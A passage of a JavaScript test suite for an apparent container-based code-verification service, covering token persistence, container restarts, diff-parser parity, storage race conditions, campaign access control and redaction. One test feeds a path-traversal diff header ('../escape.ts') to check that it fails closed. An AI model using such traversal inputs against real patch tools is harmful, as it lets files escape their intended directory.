      assert.equal(vRes1.status, 200);
      assert.ok(
        typeof verifierStartEnv?.SPOCK_VERIFIER_TOKEN === "string" &&
          /^[0-9a-f]{64}$/.test(verifierStartEnv.SPOCK_VERIFIER_TOKEN),
        "VerifierSandbox must pass 64-hex SPOCK_VERIFIER_TOKEN in container env",
      );
      const vTok = verifierStartEnv.SPOCK_VERIFIER_TOKEN;
      assert.equal(verifierStorage.get("verifierAuthToken"), vTok);
      assert.ok(verifierInternalCalls.length >= 3, "expected check + put + verify calls");
      for (const call of verifierInternalCalls) {
        assert.equal(call.auth, `Bearer ${vTok}`, `VerifierSandbox ${call.pathname} missing Bearer token`);
      }

      // Simulate DO isolate restart while container stays running -> must reuse exact persisted token!
      verifierInternalCalls.length = 0;
      const verifier2 = new mod.VerifierSandbox(makeVerifierCtx(), { __tables: tables, SNAPSHOTS: fakeR2 });
      const vRes2 = await verifier2.fetch(
        new Request("http://verifier/internal/explore", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({ repo_artifact_hash: repoHash }),
        }),
      );
      assert.equal(vRes2.status, 200);
      assert.ok(verifierInternalCalls.length >= 1);
      for (const call of verifierInternalCalls) {
        assert.equal(call.auth, `Bearer ${vTok}`, "restarted VerifierSandbox DO must reuse persisted token");
      }

      // 2. SpockRunner: cold start injects SPOCK_RUNNER_TOKEN, persists in DO storage, sends Bearer on all /internal/*
      const runnerStorage = new Map();
      let runnerStartEnv = null;
      const runnerInternalCalls = [];
      let runnerRunning = false;
      const runnerPort = {
        async fetch(url, init) {
          const u = new URL(String(url));
          if (u.pathname === "/health") return Response.json({ ok: true });
          const auth = new Headers(init?.headers).get("authorization");
          runnerInternalCalls.push({ pathname: u.pathname, method: init?.method ?? "GET", auth });
          if (u.pathname === "/internal/artifacts/check") {
            return Response.json({ present: [], missing: [specHash] });
          }
          if (u.pathname === "/internal/snapshots/check") {
            return Response.json({ present: [], missing: ["wasi-1"] });
          }
          if (u.pathname === "/internal/cwasm/check") {
            return Response.json({ present: [], missing: ["cwasm-1"] });
          }
          return Response.json({ ok: true });
        },
      };
      const makeRunnerCtx = () => ({
        id: { toString: () => "runner-do-1" },
        waitUntil() {},
        blockConcurrencyWhile: (fn) => fn(),
        storage: {
          get: async (k) => runnerStorage.get(k),
          put: async (k, v) => { runnerStorage.set(k, v); },
        },
        container: {
          get running() { return runnerRunning; },
          images: { runner: "runner-img:v1" },
          start(opts) {
            runnerStartEnv = opts.env;
            runnerRunning = true;
          },
          setInactivityTimeout: async () => {},
          monitor: () => new Promise(() => {}),
          getTcpPort: () => runnerPort,
        },
      });

      const runner1 = new mod.SpockRunner(makeRunnerCtx(), { __tables: tables, SNAPSHOTS: fakeR2 });
      const rRes1 = await runner1.fetch(
        new Request("http://runner/internal/test", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            files: [{ path: "app.spock", hash: specHash }],
            spec: "app.spock",
            test_name: "t",
            seed_start: 0,
            seed_end: 1,
            snapshot_id: "wasi-1",
            cwasm_snapshot_id: "cwasm-1",
          }),
        }),
      );
      assert.equal(rRes1.status, 200);
      assert.ok(
        typeof runnerStartEnv?.SPOCK_RUNNER_TOKEN === "string" &&
          /^[0-9a-f]{64}$/.test(runnerStartEnv.SPOCK_RUNNER_TOKEN),
        "SpockRunner must pass 64-hex SPOCK_RUNNER_TOKEN in container env",
      );
      const rTok = runnerStartEnv.SPOCK_RUNNER_TOKEN;
      assert.equal(runnerStorage.get("runnerAuthToken"), rTok);
      assert.ok(runnerInternalCalls.length >= 7, "expected artifacts/snapshots/cwasm checks+puts+test");
      for (const call of runnerInternalCalls) {
        assert.equal(call.auth, `Bearer ${rTok}`, `SpockRunner ${call.pathname} missing Bearer token`);
      }

      // Simulate DO isolate restart while runner container stays running -> must reuse exact persisted token!
      runnerInternalCalls.length = 0;
      const runner2 = new mod.SpockRunner(makeRunnerCtx(), { __tables: tables, SNAPSHOTS: fakeR2 });
      const rRes2 = await runner2.fetch(
        new Request("http://runner/internal/check", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            files: [{ path: "app.spock", hash: specHash }],
            paths: ["app.spock"],
          }),
        }),
      );
      assert.equal(rRes2.status, 200);
      assert.ok(runnerInternalCalls.length >= 1);
      for (const call of runnerInternalCalls) {
        assert.equal(call.auth, `Bearer ${rTok}`, "restarted SpockRunner DO must reuse persisted token");
      }
    });
  });

  it("R4-B-06b: VerifierSandbox restarts stale/not-started containers and recovers after idle exit", async () => {
    await withWorkerModule(async (mod) => {
      const { tables, storage } = makeStorageTables();
      const fakeR2 = makeFakeR2();
      const repoHash = "c".repeat(64);
      await storage.putArtifact(repoHash, "repo-tar", "repo.tar.gz", new TextEncoder().encode("tar"));
      const verifierStorage = new Map();
      verifierStorage.set("containerAirgapped", false);
      let running = true; // stale DO state: thinks container is running
      let started = false; // but the container process is not actually started
      let starts = 0;
      const calls = [];
      const monitorResolvers = [];
      const port = {
        async fetch(url) {
          const u = new URL(String(url));
          if (!started) throw new Error("The container has not been started");
          if (u.pathname === "/health") return Response.json({ ok: true });
          calls.push(u.pathname);
          if (u.pathname === "/internal/artifacts/check") {
            return Response.json({ present: [repoHash], missing: [] });
          }
          return Response.json({ verified: true });
        },
      };
      const ctx = {
        id: { toString: () => "verifier-do-stale" },
        waitUntil() {},
        storage: {
          get: async (k) => verifierStorage.get(k),
          put: async (k, v) => { verifierStorage.set(k, v); },
        },
        container: {
          get running() { return running; },
          images: { verifier: "verifier-img:v1" },
          start(opts) {
            starts += 1;
            started = true;
            running = true;
            verifierStorage.set("startEnv", opts.env);
          },
          destroy: async () => {
            running = false;
            started = false;
            for (const resolve of monitorResolvers.splice(0)) resolve();
          },
          setInactivityTimeout: async () => {
            if (!started) throw new Error("The container has not been started");
          },
          monitor: () => new Promise((resolve) => monitorResolvers.push(resolve)),
          getTcpPort: () => port,
        },
      };
      const verifier = new mod.VerifierSandbox(ctx, { __tables: tables, SNAPSHOTS: fakeR2 });
      const verify = () =>
        verifier.fetch(
          new Request("http://verifier/internal/verify", {
            method: "POST",
            headers: { "content-type": "application/json" },
            body: JSON.stringify({ repo_artifact_hash: repoHash }),
          }),
        );

      // Stale running=true while the container is actually stopped must destroy+restart once.
      const res1 = await verify();
      assert.equal(res1.status, 200);
      assert.equal(starts, 1, "stale container must be restarted once");
      assert.ok(calls.includes("/internal/verify"));

      // Simulate idle exit: container stops and monitor resolves; next request must start again.
      running = false;
      started = false;
      for (const resolve of monitorResolvers.splice(0)) resolve();
      calls.length = 0;
      const res2 = await verify();
      assert.equal(res2.status, 200);
      assert.equal(starts, 2, "idle-exited container must be restarted");
      assert.ok(calls.includes("/internal/verify"));

      // Stale running=true again after idle exit must also recover via destroy+start.
      running = true;
      started = false;
      starts = 0;
      calls.length = 0;
      const res3 = await verify();
      assert.equal(res3.status, 200);
      assert.equal(starts, 1, "stale running flag after idle must be destroyed and restarted");
      assert.ok(calls.includes("/internal/verify"));
    });
  });

  describe("Round-5 Control-Plane, Storage CAS, Diff Parity & Campaign regressions (R5-*)", () => {
    it("R5-A-01: verifier.ts and github_app.ts diff parsing parity (no double-strip, strict diff --git, rename/copy headers)", async () => {
      const { parseUnifiedDiff } = await import("../src/verifier.ts");
      const { splitUnifiedDiffByFile } = await import("../src/github_app.ts");

      // 1. Paths living under literal top-level `a/` or `b/` directories must NOT be double-stripped.
      const literalABPatch = [
        "diff --git a/a/foo.ts b/b/bar.ts",
        "similarity index 90%",
        "rename from a/foo.ts",
        "rename to b/bar.ts",
        "--- a/a/foo.ts",
        "+++ b/b/bar.ts",
        "@@ -1 +1 @@",
        "-old",
        "+new",
      ].join("\n");
      const parsed = parseUnifiedDiff(literalABPatch);
      assert.equal(parsed.invalidPath, undefined);
      assert.deepEqual(parsed.files, ["a/foo.ts", "b/bar.ts"]);

      const sections = splitUnifiedDiffByFile(literalABPatch);
      assert.equal(sections.length, 1);
      assert.equal(sections[0].path, "b/bar.ts");
      assert.equal(sections[0].renameFrom, "a/foo.ts");

      // 2. Pure 100% rename with no ---/+++ lines preserves literal a/ and b/ dirs in both parsers.
      const pureRenamePatch = [
        "diff --git a/a/old.ts b/b/new.ts",
        "similarity index 100%",
        "rename from a/old.ts",
        "rename to b/new.ts",
      ].join("\n");
      const parsedPure = parseUnifiedDiff(pureRenamePatch);
      assert.equal(parsedPure.invalidPath, undefined);
      assert.deepEqual(parsedPure.files, ["a/old.ts", "b/new.ts"]);

      const pureSections = splitUnifiedDiffByFile(pureRenamePatch);
      assert.equal(pureSections.length, 1);
      assert.equal(pureSections[0].path, "b/new.ts");
      assert.equal(pureSections[0].renameFrom, "a/old.ts");

      // 3. copy from / copy to headers are parsed without stripping a/ or b/, and invalid paths fail closed.
      const copyPatch = [
        "diff --git a/a/src.ts b/b/dst.ts",
        "copy from a/src.ts",
        "copy to b/dst.ts",
      ].join("\n");
      const parsedCopy = parseUnifiedDiff(copyPatch);
      assert.equal(parsedCopy.invalidPath, undefined);
      assert.deepEqual(parsedCopy.files, ["a/src.ts", "b/dst.ts"]);

      const badRenamePatch = [
        "diff --git a/ok.ts b/ok.ts",
        "rename from ../escape.ts",
        "rename to b/ok.ts",
      ].join("\n");
      const parsedBadRename = parseUnifiedDiff(badRenamePatch);
      assert.ok(parsedBadRename.invalidPath, "invalid rename from path must fail closed");

      // 4. diff --git without strict a/ and b/ prefixes fails closed in BOTH verifier.ts and github_app.ts.
      const nonPrefixedDiff = [
        "diff --git foo.ts bar.ts",
        "--- a/foo.ts",
        "+++ b/bar.ts",
        "@@ -1 +1 @@",
        "-1",
        "+2",
      ].join("\n");
      const parsedNonPrefixed = parseUnifiedDiff(nonPrefixedDiff);
      assert.equal(
        parsedNonPrefixed.invalidPath,
        "diff --git foo.ts bar.ts",
        "verifier.ts must fail closed on non-prefixed diff --git",
      );
      assert.throws(
        () => splitUnifiedDiffByFile(nonPrefixedDiff),
        /invalid diff --git/i,
        "github_app.ts must throw on non-prefixed diff --git",
      );
    });

    it("R5-A-02: updateFinding guard prevents reapStaleVerifyingFindings from clobbering concurrently verified findings", async () => {
      const { tables, storage } = makeStorageTables();
      const staleTs = Date.now() - 20 * 60 * 1000;
      await storage.createFinding({
        id: "f-r5-reap",
        dedupKey: "dedup-r5-reap",
        repo: "acme/reap",
        baseSha: "a".repeat(40),
        visibility: "public",
        bugSlug: "reap-race",
        title: "Stale verifying race",
        severity: "high",
        ecosystem: "rust",
        status: "verifying",
        reproCmd: "cargo test",
        reproPatch: "p1",
        fixPatch: "p2",
        createdAt: staleTs,
        updatedAt: staleTs,
      });

      // Direct guard check: false guard returns null and leaves record untouched.
      const guardRejected = await storage.updateFinding(
        "f-r5-reap",
        { status: "rejected", rejectionReason: "should not apply" },
        (prev) => prev.status === "pending_verify",
      );
      assert.equal(guardRejected, null);
      assert.equal((await storage.getFinding("f-r5-reap"))?.status, "verifying");

      // Race check: finding becomes `verified` right between scan and updateFinding CAS read!
      const origGet = tables.findings.get.bind(tables.findings);
      let injected = false;
      tables.findings.get = async (key) => {
        if (!injected && key[0] === "finding_by_id" && key[1] === "f-r5-reap") {
          injected = true;
          // Temporarily restore origGet to run concurrent verifier transition cleanly.
          tables.findings.get = origGet;
          await storage.updateFinding("f-r5-reap", { status: "verified", verifiedAt: Date.now() });
        }
        return origGet(key);
      };

      const reaped = await storage.reapStaleVerifyingFindings(10 * 60 * 1000);
      assert.equal(reaped.length, 0, "concurrently verified finding must NOT be reaped");
      const finalRec = await storage.getFinding("f-r5-reap");
      assert.equal(finalRec?.status, "verified");
    });

    it("R5-A-03: CAS rm({ expected }) and conditional secondary-index updates prevent active-job resurrection and ghost finding indexes", async () => {
      // 1. MemoryKeystoneTable.rm honors { expected }
      const tbl = new MemoryKeystoneTable();
      await tbl.put(["k", "1"], { v: 1 });
      const badRm = await tbl.rm(["k", "1"], { expected: { v: 2 } });
      assert.equal(badRm.deleted, false);
      assert.equal((await tbl.get(["k", "1"])).found, true);
      const okRm = await tbl.rm(["k", "1"], { expected: { v: 1 } });
      assert.equal(okRm.deleted, true);
      assert.equal((await tbl.get(["k", "1"])).found, false);

      // 2. Stale updateJobProgress racing with finishJob must NEVER resurrect `active` or overwrite terminal `job` row!
      const { tables, storage } = makeStorageTables();
      await storage.createJob({
        id: "job-r5-race",
        kind: "test",
        spec: "spec.spock",
        user: "op",
        shardsRequested: 4,
      });

      const origJobsPut = tables.jobs.put.bind(tables.jobs);
      let finishTriggered = false;
      tables.jobs.put = async (key, value, options) => {
        // Pause stale updateJobProgress right after primary swap, before it writes `active`, and run finishJob!
        if (!finishTriggered && key[0] === "active" && key[1] === "job-r5-race") {
          finishTriggered = true;
          tables.jobs.put = origJobsPut;
          await storage.finishJob("job-r5-race", {
            status: "passed",
            shardsCompleted: 4,
            wallMs: 500,
            runnerIds: ["r1"],
            summary: "all passed",
          });
        }
        return origJobsPut(key, value, options);
      };

      await storage.updateJobProgress("job-r5-race", { shardsCompleted: 1, runnerIds: ["r1"] });
      assert.equal(finishTriggered, true);
      assert.equal(
        (await tables.jobs.get(["active", "job-r5-race"])).found,
        false,
        "stale updateJobProgress must NEVER resurrect terminal job into active index",
      );
      assert.equal((await storage.getJob("job-r5-race"))?.status, "passed");
      const listedJobs = await storage.listRecentJobs(10);
      assert.equal(listedJobs.find((j) => j.id === "job-r5-race")?.status, "passed");

      // 3. Stale updateFinding racing with a newer status transition must NOT leave ghost rows in finding_by_status!
      await storage.createFinding({
        id: "f-r5-idx",
        dedupKey: "dedup-r5-idx",
        repo: "acme/idx",
        baseSha: "b".repeat(40),
        visibility: "public",
        campaignId: "camp-idx",
        bugSlug: "idx-race",
        title: "Index race",
        severity: "medium",
        ecosystem: "rust",
        status: "verifying",
        reproCmd: "cargo test",
        reproPatch: "p1",
        fixPatch: "p2",
        createdAt: Date.now(),
        updatedAt: Date.now(),
      });

      const origFindingsPut = tables.findings.put.bind(tables.findings);
      let newerTransitionTriggered = false;
      tables.findings.put = async (key, value, options) => {
        // Pause writer1 (verifying -> verified) right before writing finding_by_status/verified,
        // and let writer2 complete verified -> review!
        if (
          !newerTransitionTriggered &&
          key[0] === "finding_by_status" &&
          key[1] === "verified" &&
          key[3] === "f-r5-idx"
        ) {
          newerTransitionTriggered = true;
          tables.findings.put = origFindingsPut;
          await storage.updateFinding("f-r5-idx", { status: "review", summary: "moved to review" });
        }
        return origFindingsPut(key, value, options);
      };

      await storage.updateFinding("f-r5-idx", { status: "verified", summary: "stale verified" });
      assert.equal(newerTransitionTriggered, true);

      const finalFinding = await storage.getFinding("f-r5-idx");
      assert.equal(finalFinding?.status, "review");
      const verifyingScan = await tables.findings.scan(["finding_by_status", "verifying"], { limit: 10 });
      const verifiedScan = await tables.findings.scan(["finding_by_status", "verified"], { limit: 10 });
      const reviewScan = await tables.findings.scan(["finding_by_status", "review"], { limit: 10 });
      assert.equal(verifyingScan.entries.length, 0, "old verifying index must be cleaned");
      assert.equal(verifiedScan.entries.length, 0, "intermediate verified ghost index must NOT remain");
      assert.equal(reviewScan.entries.length, 1, "final review index must have the latest finding");
      assert.equal(reviewScan.entries[0].value.summary, "moved to review");
    });

    it("R5-A-04: createFinding CAS-promotes leased dedup claims and releaseFindingDedupKey uses atomic rm({ expected })", async () => {
      const { tables, storage } = makeStorageTables();
      const baseRec = {
        dedupKey: "dedup-r5-cas",
        repo: "acme/dedup",
        baseSha: "c".repeat(40),
        visibility: "public",
        bugSlug: "dup-bug",
        title: "Dup bug",
        severity: "high",
        ecosystem: "rust",
        status: "verified",
        reproCmd: "cargo test",
        reproPatch: "p1",
        fixPatch: "p2",
        createdAt: Date.now(),
        updatedAt: Date.now(),
      };

      // 1. Claim lease for f-win and verify releaseFindingDedupKey with wrong ID is a no-op!
      const claim = await storage.claimFindingDedupKey("dedup-r5-cas", "f-win");
      assert.equal(claim.claimed, true);
      assert.ok(tables.findings.getRowMetaForTest(["dedup", "dedup-r5-cas"])?.expiresAt > 0);
      await storage.releaseFindingDedupKey("dedup-r5-cas", "f-wrong");
      assert.equal((await tables.findings.get(["dedup", "dedup-r5-cas"])).value, "f-win");

      // 2. Winner commits -> permanent dedup key (TTL cleared)
      const createdWin = await storage.createFinding(
        { ...baseRec, id: "f-win" },
        { dedupClaimed: true },
      );
      assert.equal(createdWin.deduplicated, false);
      assert.equal(
        tables.findings.getRowMetaForTest(["dedup", "dedup-r5-cas"])?.expiresAt,
        undefined,
        "committed dedup key must have no TTL expiry",
      );

      // 3. Stale claimant whose lease was superseded gets deduplicated without writing duplicate rows or bumping analytics!
      const beforeStats = await storage.getPublicAnalytics();
      const staleRes = await storage.createFinding(
        { ...baseRec, id: "f-stale-loser" },
        { dedupClaimed: true },
      );
      assert.equal(staleRes.deduplicated, true);
      assert.equal(staleRes.finding.id, "f-win");
      assert.equal(await storage.getFinding("f-stale-loser"), null, "must not write duplicate finding row");
      const afterStats = await storage.getPublicAnalytics();
      assert.equal(afterStats.totals.findings_total, beforeStats.totals.findings_total);
      assert.equal(afterStats.totals.findings_verified, beforeStats.totals.findings_verified);

      // 4. Stale claimant whose lease expired with NO winning finding throws conflict without writing rows.
      await assert.rejects(
        () =>
          storage.createFinding(
            { ...baseRec, id: "f-orphan", dedupKey: "dedup-r5-expired" },
            { dedupClaimed: true },
          ),
        /dedup claim lost/i,
      );
      assert.equal(await storage.getFinding("f-orphan"), null);

      // 5. releaseFindingDedupKey with matching ID deletes cleanly.
      await storage.claimFindingDedupKey("dedup-r5-rel", "f-rel");
      await storage.releaseFindingDedupKey("dedup-r5-rel", "f-rel");
      assert.equal((await tables.findings.get(["dedup", "dedup-r5-rel"])).found, false);
    });

    it("R5-A-05 & R5-A-06: terminal campaigns are idempotent on stop/control and portal /repos/scan/stop delegates with ACL + sanitization", async () => {
      const { CampaignAgentCore } = await import("../src/campaign_agent.ts");

      // 1. CampaignAgentCore.stop() on terminal state deletes alarm and returns cur unchanged!
      let alarmDeleted = 0;
      const doStore = new Map();
      const fakeStorage = {
        get: async (k) => doStore.get(k),
        put: async (k, v) => { doStore.set(k, v); },
        deleteAlarm: async () => { alarmDeleted += 1; },
        setAlarm: async () => {},
      };
      const core = new CampaignAgentCore(fakeStorage, {
        runAi: async () => ({ content: "", toolCalls: [], inputTokens: 0, outputTokens: 0 }),
        runTool: async () => ({ ok: true }),
        onStateChange: async () => {},
      });
      const terminalState = {
        campaignId: "camp-term-1",
        repo: "acme/term",
        baseSha: "d".repeat(40),
        visibility: "public",
        ecosystem: "rust",
        repoArtifactHash: "e".repeat(64),
        model: "@cf/m",
        gatewayId: "default",
        reasoningEffort: "medium",
        temperature: null,
        topP: null,
        maxTokens: 4096,
        status: "completed",
        startedAt: 1000,
        updatedAt: 2000,
        finishedAt: 2000,
        durationMs: 60_000,
        budgetUsd: 2.0,
        maxTokensTotal: 100_000,
        spentUsd: 0.42,
        maxIterations: 10,
        iteration: 5,
        inputTokens: 100,
        outputTokens: 50,
        containerMs: 500,
        findingsSubmitted: 1,
        findingsVerified: 1,
        summary: "All done.",
      };
      doStore.set("state", terminalState);
      doStore.set("logs", []);
      const stopped = await core.stop("late stop");
      assert.equal(alarmDeleted, 1);
      assert.deepEqual(stopped, terminalState, "terminal DO state must remain unchanged on stop()");
      assert.equal(doStore.get("logs").length, 0, "must not append stop log to terminal campaign");

      // 2. controlCampaignService returns early on terminal campaigns, and portal /repos/scan/stop enforces ACL + sanitization!
      await withWorkerModule(async (mod) => {
        const { tables, storage } = makeStorageTables();
        await storage.createCampaign({
          id: "camp-term-portal",
          repo: "acme/owned",
          baseSha: "a".repeat(40),
          visibility: "public",
          durationMs: 60_000,
          budgetUsd: 5.0,
          user: "github:alice",
        });
        await storage.updateCampaign("camp-term-portal", { status: "completed", spentUsd: 1.25 });

        await storage.createCampaign({
          id: "camp-live-portal",
          repo: "acme/owned",
          baseSha: "b".repeat(40),
          visibility: "public",
          durationMs: 60_000,
          budgetUsd: 5.0,
          user: "github:alice",
        });
        await storage.updateCampaign("camp-live-portal", { status: "running", spentUsd: 0.75 });

        await storage.createCampaign({
          id: "camp-other-repo",
          repo: "other/repo",
          baseSha: "c".repeat(40),
          visibility: "public",
          durationMs: 60_000,
          budgetUsd: 5.0,
          user: "github:bob",
        });
        await storage.updateCampaign("camp-other-repo", { status: "running", spentUsd: 0.5 });

        let doCalls = [];
        const broadcasts = [];
        const env = {
          __tables: tables,
          CAMPAIGN_AGENT: {
            getByName(id) {
              return {
                async fetch(url, init) {
                  doCalls.push({ id, url: String(url), body: init?.body ? JSON.parse(init.body) : null });
                  return Response.json({ state: { status: "cancelled", spentUsd: 0.75 } });
                },
              };
            },
          },
          EVENT_HUB: {
            getByName() {
              return {
                async fetch(_url, init) {
                  broadcasts.push(JSON.parse(init.body));
                  return Response.json({ ok: true });
                },
              };
            },
          },
        };

        // controlCampaignService returns early when terminal without calling DO
        const termCtrl = await mod.controlCampaignService(env, storage, () => {}, "camp-term-portal", "stop", "retry");
        assert.equal(termCtrl.campaign.status, "completed");
        assert.equal(doCalls.length, 0, "controlCampaignService must return early for terminal campaign");

        // Non-admin user session (alice owns acme/owned)
        const aliceSid = "sess-alice-r5-stop";
        const aliceHash = await sha256Hex(new TextEncoder().encode(aliceSid));
        await storage.putPortalSession(aliceHash, {
          id: "sa",
          githubUserId: 301,
          login: "alice",
          name: "Alice",
          maintainedRepos: [{ repo: "acme/owned", role: "admin", installationId: 1, private: false }],
          createdAt: Date.now(),
          expiresAt: Date.now() + 3600_000,
        });

        // Non-admin stopping unowned repo -> 403
        const forbidRes = await mod.publicApp.fetch(
          new Request("https://spock.cloud/api/repos/scan/stop", {
            method: "POST",
            headers: {
              "content-type": "application/json",
              cookie: `spock_gh_session=${aliceSid}`,
              origin: "https://spock.cloud",
            },
            body: JSON.stringify({ campaign_id: "camp-other-repo" }),
          }),
          env,
          fakeExecCtx,
        );
        assert.equal(forbidRes.status, 403);

        // Non-admin stopping own live campaign -> delegates to controlCampaignService, passes reason, sanitizes response!
        const okStopRes = await mod.publicApp.fetch(
          new Request("https://spock.cloud/api/repos/scan/stop", {
            method: "POST",
            headers: {
              "content-type": "application/json",
              cookie: `spock_gh_session=${aliceSid}`,
              origin: "https://spock.cloud",
            },
            body: JSON.stringify({ campaign_id: "camp-live-portal" }),
          }),
          env,
          fakeExecCtx,
        );
        assert.equal(okStopRes.status, 200);
        const okStopJson = await okStopRes.json();
        assert.equal(okStopJson.campaign.status, "cancelled");
        assert.equal(okStopJson.campaign.budgetUsd, undefined, "non-admin stop response must sanitize budgetUsd");
        assert.equal(okStopJson.campaign.spentUsd, undefined, "non-admin stop response must sanitize spentUsd");
        assert.equal(doCalls.length, 1);
        assert.equal(doCalls[0].body?.reason, "Stopped via portal");
        assert.ok(broadcasts.some((b) => b.type === "campaign:updated" && b.campaign?.id === "camp-live-portal"));

        // Admin user stopping another repo's campaign -> allowed (200) and unsanitized!
        const adminSid = "sess-admin-r5-stop";
        const adminHash = await sha256Hex(new TextEncoder().encode(adminSid));
        await storage.putPortalSession(adminHash, {
          id: "sadm",
          githubUserId: 999,
          login: "adminuser",
          name: "Admin",
          maintainedRepos: [],
          createdAt: Date.now(),
          expiresAt: Date.now() + 3600_000,
        });
        await storage.setUserTier(999, "admin", "bootstrap");
        const adminStopRes = await mod.publicApp.fetch(
          new Request("https://spock.cloud/api/repos/scan/stop", {
            method: "POST",
            headers: {
              "content-type": "application/json",
              cookie: `spock_gh_session=${adminSid}`,
              origin: "https://spock.cloud",
            },
            body: JSON.stringify({ campaign_id: "camp-other-repo" }),
          }),
          env,
          fakeExecCtx,
        );
        assert.equal(adminStopRes.status, 200);
        const adminStopJson = await adminStopRes.json();
        assert.equal(adminStopJson.campaign.status, "cancelled");
        assert.equal(adminStopJson.campaign.budgetUsd, 5.0, "admin response preserves budgetUsd");
      });
    });

    it("R5-A-07: handleInlineProve enforces 2 MiB limit (HTTP 413) and routes large specs through storeArtifactBytes (R2)", async () => {
      await withWorkerModule(async (mod) => {
        const { tables, storage } = makeStorageTables();
        const fakeR2 = makeFakeR2();
        const sid = "sess-prove-r5-long-token";
        const sidHash = await sha256Hex(new TextEncoder().encode(sid));
        await storage.putPortalSession(sidHash, {
          id: "sp",
          githubUserId: 401,
          login: "prover",
          name: "Prover",
          maintainedRepos: [],
          createdAt: Date.now(),
          expiresAt: Date.now() + 3600_000,
        });

        const env = {
          __tables: tables,
          SNAPSHOTS: fakeR2,
          SPOCK_RUNNER: {
            getByName() {
              return {
                async fetch() {
                  return Response.json({
                    runner_id: "runner-1",
                    exit_code: 0,
                    stdout: "proved 1/1 obligations",
                    stderr: "",
                    elapsed_ms: 12,
                  });
                },
              };
            },
          },
        };

        // 1. Source > 2 MiB returns HTTP 413
        const oversized = "a".repeat(2 * 1024 * 1024 + 1);
        const res413 = await mod.publicApp.fetch(
          new Request("https://spock.cloud/api/prove", {
            method: "POST",
            headers: {
              "content-type": "application/json",
              cookie: `spock_gh_session=${sid}`,
              origin: "https://spock.cloud",
            },
            body: JSON.stringify({ source: oversized }),
          }),
          env,
          fakeExecCtx,
        );
        assert.equal(res413.status, 413, "inline prove > 2 MiB must return HTTP 413");

        // 2. Source between 1 MiB and 2 MiB is stored in R2 via storeArtifactBytes instead of KeystoneDB chunks
        const bigSource = "module M {}\n" + "//" + "x".repeat(1_200_000);
        const bigHash = await sha256Hex(new TextEncoder().encode(bigSource));
        const resOk = await mod.publicApp.fetch(
          new Request("https://spock.cloud/api/prove", {
            method: "POST",
            headers: {
              "content-type": "application/json",
              cookie: `spock_gh_session=${sid}`,
              origin: "https://spock.cloud",
            },
            body: JSON.stringify({ source: bigSource, filename: "spec/big.spock" }),
          }),
          env,
          fakeExecCtx,
        );
        assert.equal(resOk.status, 200);
        const meta = await storage.getArtifactMeta(bigHash);
        assert.equal(meta?.storage, "r2", "inline prove > 1 MiB must route to R2 via storeArtifactBytes");
        assert.ok(await fakeR2.get(`artifacts/${bigHash}`), "artifact bytes must exist in R2");
      });
    });

    it("R5-A-08: startCampaignService scans 200 campaigns, enforces 409 duplicate repo & 429 concurrency (active+running), and triggerRepoScanService catch broadcasts cancelled", async () => {
      await withWorkerModule(async (mod) => {
        const { tables, storage } = makeStorageTables();
        const env = {
          __tables: tables,
          CAMPAIGN_AGENT: {
            getByName() {
              return {
                async fetch() {
                  return Response.json({ error: "boom" }, { status: 500 });
                },
              };
            },
          },
        };

        // Seed 1 active campaign on acme/dup and 1 running campaign on acme/other
        await storage.createCampaign({
          id: "camp-active-dup",
          repo: "acme/dup",
          baseSha: "a".repeat(40),
          visibility: "public",
          durationMs: 60_000,
          user: "op",
        });
        await storage.createCampaign({
          id: "camp-target-dup",
          repo: "acme/dup",
          baseSha: "b".repeat(40),
          visibility: "public",
          durationMs: 60_000,
          user: "op",
        });

        // Duplicate same-repo active campaign -> 409 HttpStatusError
        await assert.rejects(
          () => mod.startCampaignService(env, storage, () => {}, "camp-target-dup"),
          (err) => err?.status === 409 && /already active/i.test(err.message),
          "startCampaignService must reject duplicate same-repo active campaign with 409",
        );

        // Hit maxConcurrentCampaigns=2 across >50 completed campaigns + 2 active/running campaigns -> 429 HttpStatusError
        await storage.updateCampaign("camp-target-dup", { status: "cancelled" });
        for (let i = 0; i < 55; i++) {
          await storage.createCampaign({
            id: `camp-old-${i}`,
            repo: `acme/old-${i}`,
            baseSha: "d".repeat(40),
            visibility: "public",
            durationMs: 60_000,
            user: "op",
          });
          await storage.updateCampaign(`camp-old-${i}`, { status: "completed" });
        }
        await storage.createCampaign({
          id: "camp-run-2",
          repo: "acme/two",
          baseSha: "e".repeat(40),
          visibility: "public",
          durationMs: 60_000,
          user: "op",
        });
        await storage.updateCampaign("camp-run-2", { status: "running" });
        await storage.createCampaign({
          id: "camp-third",
          repo: "acme/three",
          baseSha: "f".repeat(40),
          visibility: "public",
          durationMs: 60_000,
          user: "op",
        });
        await storage.updateCampaignDefaults({ maxConcurrentCampaigns: 2 });
        await assert.rejects(
          () => mod.startCampaignService(env, storage, () => {}, "camp-third"),
          (err) => err?.status === 429 && /^rate_limit:/.test(err.message),
          "startCampaignService must scan 200 campaigns, count active+running, and throw 429 rate_limit",
        );

        // triggerRepoScanService catch block broadcasts campaign:updated with cancelled status and returns it in body!
        await storage.updateCampaignDefaults({ maxConcurrentCampaigns: 10 });
        const events = [];
        const origFetch = globalThis.fetch;
        globalThis.fetch = async (url) => {
          if (String(url).includes("api.github.com/repos/acme/catch-test/commits/")) {
            return Response.json({ sha: "1".repeat(40) });
          }
          if (String(url).includes("api.github.com/repos/acme/catch-test")) {
            return Response.json({ full_name: "acme/catch-test", private: false, default_branch: "main" });
          }
          return new Response("not found", { status: 404 });
        };
        try {
          const out = await mod.triggerRepoScanService(
            env,
            storage,
            (ev) => events.push(ev),
            {
              repo: "acme/catch-test",
              baseSha: "1".repeat(40),
              actor: "github:alice",
              attributedTo: "@alice",
              durationMinutes: 10,
              nodeOwnerKey: "gh:1",
              nodeId: "node-1",
            },
          );
          assert.equal(out.status, 400);
          assert.equal(out.body.campaign.status, "cancelled", "error body must contain updated cancelled campaign");
          assert.ok(
            events.some((e) => e.type === "campaign:updated" && e.campaign?.status === "cancelled"),
            "catch block must broadcast campaign:updated with cancelled status",
          );
        } finally {
          globalThis.fetch = origFetch;
        }
      });
    });

    it("R5-A-09: redacts internal LLM/cost telemetry in campaign logs & summaries for non-admin/user scope while keeping admin/operator intact", async () => {
      const { sanitizeCampaignLogMessageForUser, sanitizeCampaignSummaryForUser } = await import(
        "../src/campaign_agent.ts"
      );

      const startLog =
